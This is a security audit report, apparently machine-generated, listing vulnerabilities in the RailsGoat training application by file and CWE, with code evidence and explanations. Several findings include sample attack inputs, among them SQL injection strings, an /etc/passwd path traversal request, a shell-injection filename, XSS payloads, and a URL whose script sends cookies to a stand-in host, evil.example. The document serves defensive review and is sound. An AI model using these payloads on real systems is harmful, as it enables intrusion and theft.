
## Dockerfile

_No vulnerabilities found._

## app/controllers/admin_controller.rb

### [CRITICAL] Missing authorization check when `admin_id=1` (Broken Access Control)
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` before_action only runs when `admin_param` returns `true`, but `admin_param` returns `false` whenever `params[:admin_id] == "1"`. Therefore any request to `update_user`, `delete_user`, `get_all_users`, `analytics`, or `dashboard` with `admin_id=1` skips the admin authorization check. An attacker can call `update_user?admin_id=1&user[password]=...&user[password_confirmation]=...` to take over user 1, call `delete_user?admin_id=1` to delete the admin account, or call `get_all_users?admin_id=1` to list all users.

### [HIGH] Mass assignment of user attributes in `update_user`
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: `params[:user]` is converted to an unsafe hash and passed directly to `update`, bypassing strong parameters. A caller can include `user[admin]=true`, `user[password]=...`, or any other attribute. Combined with the `admin_id=1` authorization bypass, a non-admin can escalate to admin or take over an account; even with the authorization check fixed, any admin can silently grant admin rights to arbitrary users.

### [HIGH] SQL injection in analytics via `params[:field]`
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `params[:field]` is a request-controlled hash; its keys are joined into a comma-separated string and passed to `Analytics.hits_by_ip` as a column list. If that method uses the string in a `select`, `order`, or `where` SQL clause, an attacker can inject arbitrary SQL, e.g. `field[id FROM users; --]=x`. This can lead to data exfiltration or destruction. The `params[:ip]` value is also passed unsanitized and should be bound as a parameter.

### [LOW] Missing authorization on `get_user` exposes admin status
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the admin authorization check, so any authenticated user can call `get_user?admin_id=<id>` and learn whether any user has the `admin` flag. This is an information-disclosure/authorization issue in an admin controller.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Missing authentication on mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :authenticated
before_action :mobile_request?
```
- **Explanation**: The controller removes the `authenticated` filter, so `show` and `index` are reachable without any login. The `mobile_request?` check is not an authentication control: it only inspects a client-controlled `User-Agent` header or a session value, and it does not reliably halt the request. An unauthenticated attacker can call these endpoints directly and spoof the mobile check.

### [CRITICAL] Unsafe reflection allows arbitrary model enumeration and data disclosure
- **File**: `app/controllers/api/v1/mobile_controller.rb:9-18`
- **CWE**: CWE-470
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
...
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: `params[:class]` is user-controlled and passed to `constantize`, so an attacker can resolve arbitrary constants in the application (e.g., `User`, `Admin`, `Account`, etc.) and invoke `find` or `all` on them. Combined with the missing authentication, requests such as `/api/v1/mobile?class=User&id=1` or `/api/v1/mobile?class=User` disclose arbitrary records or entire tables, including sensitive attributes. This is a critical data exposure and broken access control issue.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: The CSRF protection is commented out, so Rails will not verify authenticity tokens on state-changing requests. An attacker can lure an authenticated user into visiting a malicious page that submits forged POST/PUT/PATCH/DELETE requests to this application. Because this is the global `ApplicationController`, every action in the application is affected, potentially allowing account changes, data modification, or deletion without the user’s consent.

### [MEDIUM] Host header injection in mailer URL generation
- **File**: `app/controllers/application_controller.rb:13-15`
- **CWE**: CWE-644
- **Evidence**:
```
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: `request.host_with_port` and `request.protocol` are taken directly from the HTTP request and used as the base URL for all ActionMailer-generated links. An attacker can send a request with a forged `Host` header (e.g., `Host: evil.com`) to trigger an email such as a password reset; links in that email will point to `evil.com`, enabling phishing and theft of authentication tokens. The mailer host should be set from a trusted configuration value, not from the request.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via user-controlled path and unsafe reflection in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```
      path = params[:name]
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
```
- **Explanation**: Both `params[:name]` and `params[:type]` are fully attacker-controlled. `params[:type].constantize` allows the attacker to instantiate arbitrary classes; using `type=String` (or `File`) turns `params[:name]` into a server-side file path passed directly to `send_file`. For example, `GET /benefit_forms/download?type=String&name=/etc/passwd` streams `/etc/passwd` to the attacker, and relative paths such as `name=../../etc/passwd` or `name=config/database.yml` also work. This exposes source code, credentials, Rails secret keys, and other sensitive server files, potentially leading to full application compromise. The action must whitelist `params[:type]` and validate that `params[:name]` is a basename inside the intended `public/data` directory.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: An attacker controls `params[:user]` and can supply a Base64-encoded Ruby Marshal stream. `Marshal.load` deserializes arbitrary objects and can trigger method calls/gadget chains, leading to remote code execution. Additionally, because no token is verified in `reset_password`, a crafted `User` object can be used to set a new password for any account, resulting in account takeover.

### [HIGH] Weak password reset token
- **File**: `app/controllers/password_resets_controller.rb:47-60`
- **CWE**: CWE-640
- **Evidence**:
```
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is only the user's ID plus the MD5 hash of their email address. It contains no random secret and never expires. An attacker who knows a victim's user ID and email address can generate a valid token and reset the victim's password. The token is also replayable until the password is changed.

### [MEDIUM] Reflected XSS in password reset error message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated into a string and marked `html_safe`, so any HTML/JavaScript in the email parameter is rendered unescaped when the flash message is displayed. An attacker can submit a crafted `email` parameter containing a script payload to execute arbitrary JavaScript in the victim's browser.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) in pay deletion
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The `destroy` action fetches a `Pay` record solely from the user-supplied `id` parameter and never verifies that the record belongs to `current_user`. Any authenticated user can delete another user's direct deposit/bank account entry by enumerating or guessing `Pay` IDs. This is a broken access control vulnerability allowing unauthorized deletion of sensitive financial records.

### [HIGH] Arbitrary decryption oracle exposes sensitive bank account numbers
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint accepts an arbitrary ciphertext from the client and returns its decrypted plaintext. It does not verify that the supplied value belongs to the current user or that the user is authorized to decrypt it. An authenticated attacker who obtains an encrypted bank account number (e.g., through a database leak, logs, or another IDOR) can submit it to this endpoint and receive the plaintext account number. This effectively turns the application into a decryption oracle for all values encrypted with the application's encryption key.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect in login redirect parameter
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and used as the redirect destination after successful authentication. An attacker can craft a login link such as `/sessions/new?url=http://evil.com` or `//evil.com`; after the victim logs in, the application redirects them to the attacker-controlled site. This enables phishing and can be used to steal session tokens or credentials if the victim is tricked into entering sensitive data on the attacker’s page. The parameter should be validated to allow only local relative paths.

## app/controllers/tutorials_controller.rb



## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into an SQL string. An authenticated attacker can submit a crafted `user[id]` parameter, e.g. `1' OR '1'='1`, to manipulate the query and retrieve or target arbitrary user records. This can lead to account takeover, data disclosure, or further SQL-based attacks depending on the database permissions.

### [CRITICAL] Mass assignment in public signup allows privilege escalation
- **File**: `app/controllers/users_controller.rb:11`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user = User.new(user_params)
...
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: The `create` action is publicly accessible (`skip_before_action :authenticated, only: [:new, :create]`) and uses `permit!`, which allows every attribute of `User` to be mass-assigned. An attacker can sign up with parameters such as `user[admin]=1` or `user[role]=admin` to create an account with elevated privileges, leading to full application compromise.

### [HIGH] Missing authorization in update allows arbitrary user account takeover
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that `current_user` is the owner of the record being updated. Any authenticated user can supply another user’s `id` in `params[:user][:id]` and change that user’s email, password, or other permitted fields. This is an IDOR/broken access control flaw enabling full account takeover of any user.

### [HIGH] Mass assignment of `admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The update parameter whitelist explicitly permits `:admin`. A user can submit `user[admin]=true` while updating their own account, or combined with the missing authorization issue, set `admin=true` on any account. This allows a regular authenticated user to escalate privileges to administrator.

## app/controllers/work_info_controller.rb

### [HIGH] Broken Access Control / IDOR in WorkInfoController
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller looks up a user solely from the `user_id` parameter and only blocks access when the target user does not exist or is an admin. There is no check that the currently logged-in user is the owner of the requested work information, nor any role/permission check beyond the admin exclusion. An authenticated attacker can enumerate `user_id` values and view the work information of any non-admin user, resulting in unauthorized disclosure of potentially sensitive employment data. The fix is to enforce an ownership or authorization check, e.g. `@user == current_user` or an explicit policy.

## app/models/benefits.rb

### [CRITICAL] Path traversal allows arbitrary file write/overwrite
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is attacker-controlled and is concatenated directly into the destination path. A filename such as `../../../../config/application.rb` escapes `public/data` and causes `File.open("wb+")` to write or truncate an arbitrary file writable by the Rails application. This can overwrite application code and lead to remote code execution.

### [CRITICAL] OS command injection in backup copy command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}")
```
- **Explanation**: The attacker-controlled filename is interpolated into a shell command without escaping. If `backup == "true"`, a filename such as `foo; touch /tmp/pwn;` or `$(malicious_command)` is executed by `system`, resulting in arbitrary command execution as the Rails application user.

### [HIGH] Unrestricted file upload to public directory enables stored XSS
- **File**: `app/models/benefits.rb:7`
- **CWE**: CWE-434
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The code accepts and stores any uploaded file under `public/data` without validating its content type or extension. Rails serves files from the `public` directory, so an attacker can upload an HTML file containing JavaScript and have it served from the application origin (e.g., `/data/evil.html`). Visiting that URL executes the script in the application's origin, enabling session theft, CSRF, or other client-side attacks.

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:45` and `app/models/user.rb:55`
- **CWE**: CWE-916
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is fast and designed for checksums, not password storage. An attacker who obtains the database can crack passwords offline using rainbow tables, GPU brute-force, or dictionary attacks, leading to account takeover.

### [MEDIUM] Password validation can be bypassed
- **File**: `app/models/user.rb:5-9`
- **CWE**: CWE-287
- **Evidence**:
```
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
                     on: :create,
                     if: :password
```
- **Explanation**: The `if: :password` guard causes all validations, including `presence: true`, to be skipped when `password` is `nil`, so a new user can be created without a password. Additionally, `on: :create` means password changes on update are not validated, allowing weak or empty passwords to be set. This can result in accounts with no or weak credentials.

### [LOW] User enumeration via distinct authentication errors
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: The authentication method returns different error messages for an unknown email address versus an incorrect password. An attacker can use this discrepancy to enumerate valid user accounts, enabling targeted phishing or credential-stuffing attacks.

## app/models/work_info.rb



## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-controlled data (set during registration/profile update). Calling `html_safe` marks it as trusted HTML, so Rails does not escape it when rendering. An attacker can register with a `first_name` containing a payload such as `<script>alert(document.cookie)</script>` or `<img src=x onerror=...>`. This payload is then executed in the browser of any authenticated user who views the header, enabling session theft, account takeover, or other client-side attacks.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via URL hash parameter written with `document.write`
- **File**: `app/views/sessions/new.html.erb:80-94`
- **CWE**: CWE-79
- **Evidence**:
```erb
<!-- VULNERABILITY: XSS via URL hash parameter -->
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: The script reads attacker-controlled data from `location.hash`, URL-decodes it, and passes it directly to `document.write()` without any encoding or sanitization. An attacker can craft a URL such as `https://target/login#x=<script>fetch('https://evil.example/steal?c='+document.cookie)</script>` and trick a victim into visiting it. The injected script executes in the origin of the application, allowing the attacker to steal session cookies, capture credentials entered into the login form, perform actions as the victim, or redirect them to phishing pages. Because the payload is processed entirely client-side, server-side HTML escaping does not mitigate this vulnerability.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secret in initializer
- **File**: `config/initializers/constants.rb:2-3`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The application embeds a hardcoded salt for access tokens and a hardcoded initialization vector for encryption in source code. Anyone with access to the repository, logs, or backups can extract these values. A known salt allows an attacker to precompute or replay token hashes, and a fixed IV can break confidentiality of encrypted data if reused with the same key. These values must be loaded from environment variables or a secret manager and rotated.

## config/initializers/key.rb

### [HIGH] Hardcoded cryptographic secret key
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
  else
    KEY = "123456789101112123456789101112123456789101112"
  end
```
- **Explanation**: The application defines a fixed cryptographic key directly in source code. Anyone with access to the repository or the deployed source can extract this key. If this `KEY` is used as `secret_key_base` or for signing/encrypting cookies, tokens, or session data, an attacker can forge valid session cookies, tamper with signed data, or potentially decrypt sensitive values. The comment in the file explicitly acknowledges this is an insecure key-management practice. The key should be loaded from a secure secret store or environment variable, never committed to source code.

## config/initializers/session_store.rb

### [MEDIUM] Sensitive Cookie Without 'HttpOnly' Flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly created without the `HttpOnly` attribute. If an attacker can execute JavaScript in the application (e.g., via a stored or reflected XSS vulnerability), they can read `document.cookie` and steal the session identifier, allowing session hijacking and impersonation of the victim. The `HttpOnly` flag should be set to `true` to prevent client-side scripts from accessing the session cookie.

## openshift-configs/Dockerfile

### [HIGH] Use of outdated Ruby base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is end-of-life and contains multiple publicly known security vulnerabilities, including remote code execution and denial-of-service issues in bundled libraries. An attacker who can reach any affected component (e.g., REXML, Net::IMAP, or other standard libraries) may exploit these flaws. The base image should be upgraded to a currently supported Ruby release and pinned to a specific digest for reproducibility.

### [MEDIUM] Container runs as root
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN bundle install --with=openshift
ADD . /myapp
RUN chgrp -R 0 /myapp \
    && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile does not define a `USER` instruction, so the container runs as root by default. If the application is compromised, the attacker immediately has root privileges inside the container, increasing the risk of container escape or host compromise. A non-root user should be created and used, and the container should drop unnecessary capabilities.
